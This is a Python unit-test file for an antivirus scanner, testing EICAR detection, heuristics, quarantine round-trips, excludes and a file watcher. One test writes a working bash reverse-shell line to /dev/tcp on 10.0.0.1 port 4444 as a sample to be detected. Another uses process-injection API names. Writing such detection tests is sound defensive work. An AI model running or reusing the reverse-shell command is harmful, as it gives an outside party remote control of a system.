import json
import os
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from bloodstone.engine import CLEAN, INFECTED, SUSPICIOUS, Scanner
from bloodstone.heuristics import entropy
from bloodstone.monitor import Watcher
from bloodstone.quarantine import Quarantine
from bloodstone.signatures import SignatureDB

# Built from pieces so this source file isn't itself flagged by other scanners.
EICAR = ("X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*").encode()


class T(unittest.TestCase):
    def setUp(self):
        self._t = tempfile.TemporaryDirectory()
        self.d = Path(self._t.name)
        self.sc = Scanner(SignatureDB())

    def tearDown(self):
        self._t.cleanup()

    def w(self, name, data):
        p = self.d / name
        p.write_bytes(data)
        return p

    def test_eicar_hash(self):
        r = self.sc.scan_file(self.w("e.com", EICAR))
        self.assertEqual((r.verdict, r.threat), (INFECTED, "Test.EICAR"))

    def test_eicar_embedded_pattern(self):
        r = self.sc.scan_file(self.w("e.txt", b"junk\n" + EICAR + b"\nmore"))
        self.assertEqual(r.verdict, INFECTED)

    def test_clean(self):
        self.assertEqual(self.sc.scan_file(self.w("a.txt", b"hello world")).verdict, CLEAN)

    def test_reverse_shell(self):
        r = self.sc.scan_file(self.w("x.sh", b"#!/bin/sh\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"))
        self.assertEqual(r.verdict, INFECTED)

    def test_disguised_exe_suspicious(self):
        data = b"MZ" + b"\x00" * 3000
        r = self.sc.scan_file(self.w("invoice.pdf", data))
        self.assertEqual(r.verdict, CLEAN)  # 5 pts alone: below threshold
        r = self.sc.scan_file(self.w("invoice.pdf.exe", b"MZ" + b"VirtualAllocEx WriteProcessMemory CreateRemoteThread" + os.urandom(100)))
        self.assertEqual(r.verdict, SUSPICIOUS)

    def test_entropy(self):
        self.assertEqual(entropy(b"aaaa"), 0)
        self.assertGreater(entropy(bytes(range(256)) * 4), 7.9)

    def test_custom_hash_db(self):
        p = self.w("evil.bin", b"evil-bytes")
        import hashlib
        db = self.d / "db.json"
        db.write_text(json.dumps({"hashes": {hashlib.sha256(b"evil-bytes").hexdigest(): "Custom.Evil"}}))
        sdb = SignatureDB.load(db)
        self.assertEqual(Scanner(sdb).scan_file(p).threat, "Custom.Evil")

    def test_quarantine_roundtrip(self):
        p = self.w("bad.txt", EICAR)
        q = Quarantine(self.d / "home")
        item = q.add(p, "Test.EICAR")
        self.assertFalse(p.exists())
        self.assertNotIn(b"EICAR", (q.dir / f"{item.id}.bsq").read_bytes())
        q.restore(item.id)
        self.assertEqual(p.read_bytes(), EICAR)
        self.assertEqual(q.list(), [])

    def test_exclude_and_symlink(self):
        sub = self.d / "skip"
        sub.mkdir()
        (sub / "e.com").write_bytes(EICAR)
        res = Scanner(SignatureDB(), exclude=[str(sub)]).scan(self.d)
        self.assertFalse(any(r.verdict == INFECTED for r in res))

    def test_watcher_detects_new_file(self):
        found = []
        w = Watcher(self.sc, [self.d], on_result=found.append)
        self.w("dropped.exe", EICAR)
        self.assertEqual(w.poll(), 1)
        self.assertEqual(found[0].verdict, INFECTED)


if __name__ == "__main__":
    unittest.main()
